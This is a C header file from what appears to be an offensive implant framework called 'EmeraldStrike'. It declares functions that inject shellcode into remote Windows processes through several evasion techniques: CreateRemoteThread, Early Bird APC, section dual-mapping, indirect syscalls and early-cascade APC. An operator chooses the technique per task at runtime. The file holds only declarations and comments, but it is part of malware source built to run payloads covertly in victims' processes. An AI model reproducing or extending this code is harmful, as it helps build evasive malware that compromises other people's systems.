#ifndef EMERALDSTRIKE_INJECTION_H
#define EMERALDSTRIKE_INJECTION_H

#include "../common.h"
#include "../config.h"

// ─── v2 technique selector ───
// v1 selected ONE technique at build time via the INJECTION_TECHNIQUE gate
// (one translation unit compiled, the rest #if'd out). v2 compiles both
// techniques unconditionally and shinject picks per task at runtime.
// Values match the v1 config.h constants (INJECT_APC=1, INJECT_CRT=0) so
// build-time INJECTION_TECHNIQUE fallbacks keep working if ever revived.
typedef enum _ES_INJECTION_TECHNIQUE {
    ES_INJECT_CRT = INJECT_CRT,   // 0 — plain CreateRemoteThread (CFG caveat documented in injection_crt.cc)
    ES_INJECT_APC = INJECT_APC,   // 1 — CFG-safe Early Bird (default)
    ES_INJECT_SECTION = INJECT_SECTION,       // 2 — NtCreateSection dual view (P4-B)
    ES_INJECT_CUSTOM = INJECT_CUSTOM,         // 3 — operator-defined scaffold (P4-B)
    ES_INJECT_HELLSHALL = INJECT_HELLSHALL,   // 4 — indirect-syscall injection (P4-B)
    ES_INJECT_CASCADE = INJECT_CASCADE,       // 5 — early-cascade shim APC, spawn-only (P4-B)
} ES_INJECTION_TECHNIQUE;

// ─── Techniques (one translation unit each, src/evasion/injection_<tech>.cc) ───
// Both are ALWAYS compiled in v2 — no per-build #if gate. Each writes the
// shellcode into the target and starts it; returns the created remote
// thread handle (caller closes it), or NULL on failure with *step set to
// the failing stage for error reporting.
HANDLE inject_apc(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step);
HANDLE inject_crt(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step);

// ─── P4-B additions (ported v1 techniques; TUs always compiled) ───
// section: NtCreateSection dual-view (needs the Nt* entries in Win32 table)
HANDLE inject_section(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step);
// custom: tasking-supplied stage technique
HANDLE inject_custom(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step);
// cascade: early-cascade shim APC — target MUST be a freshly spawned
// SUSPENDED process (spawn flows); takes the initial thread handle
HANDLE inject_cascade(PINSTANCE inst, HANDLE hProcess, HANDLE hInitialThread, BYTE* shellcode, DWORD sc_len, DWORD* step);
// hellshall: indirect-syscall injection (x64 only); needs hellshall_init
// to have resolved the syscall table; via_early_bird routes to the
// suspended initial thread
HANDLE inject_hellshall(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step, BOOL via_early_bird);

// ─── P4-D: pid-targeting convenience wrappers (v1 API; implemented in
// injection.cc — open the pid, dispatch the build technique, close up) ───
BOOL inject_shellcode(PINSTANCE inst, DWORD pid, BYTE* shellcode, DWORD sc_len, DWORD* step);
HANDLE inject_shellcode_into(PINSTANCE inst, HANDLE hProcess, HANDLE hInitialThread, BYTE* shellcode, DWORD sc_len, DWORD* step);

#endif // EMERALDSTRIKE_INJECTION_H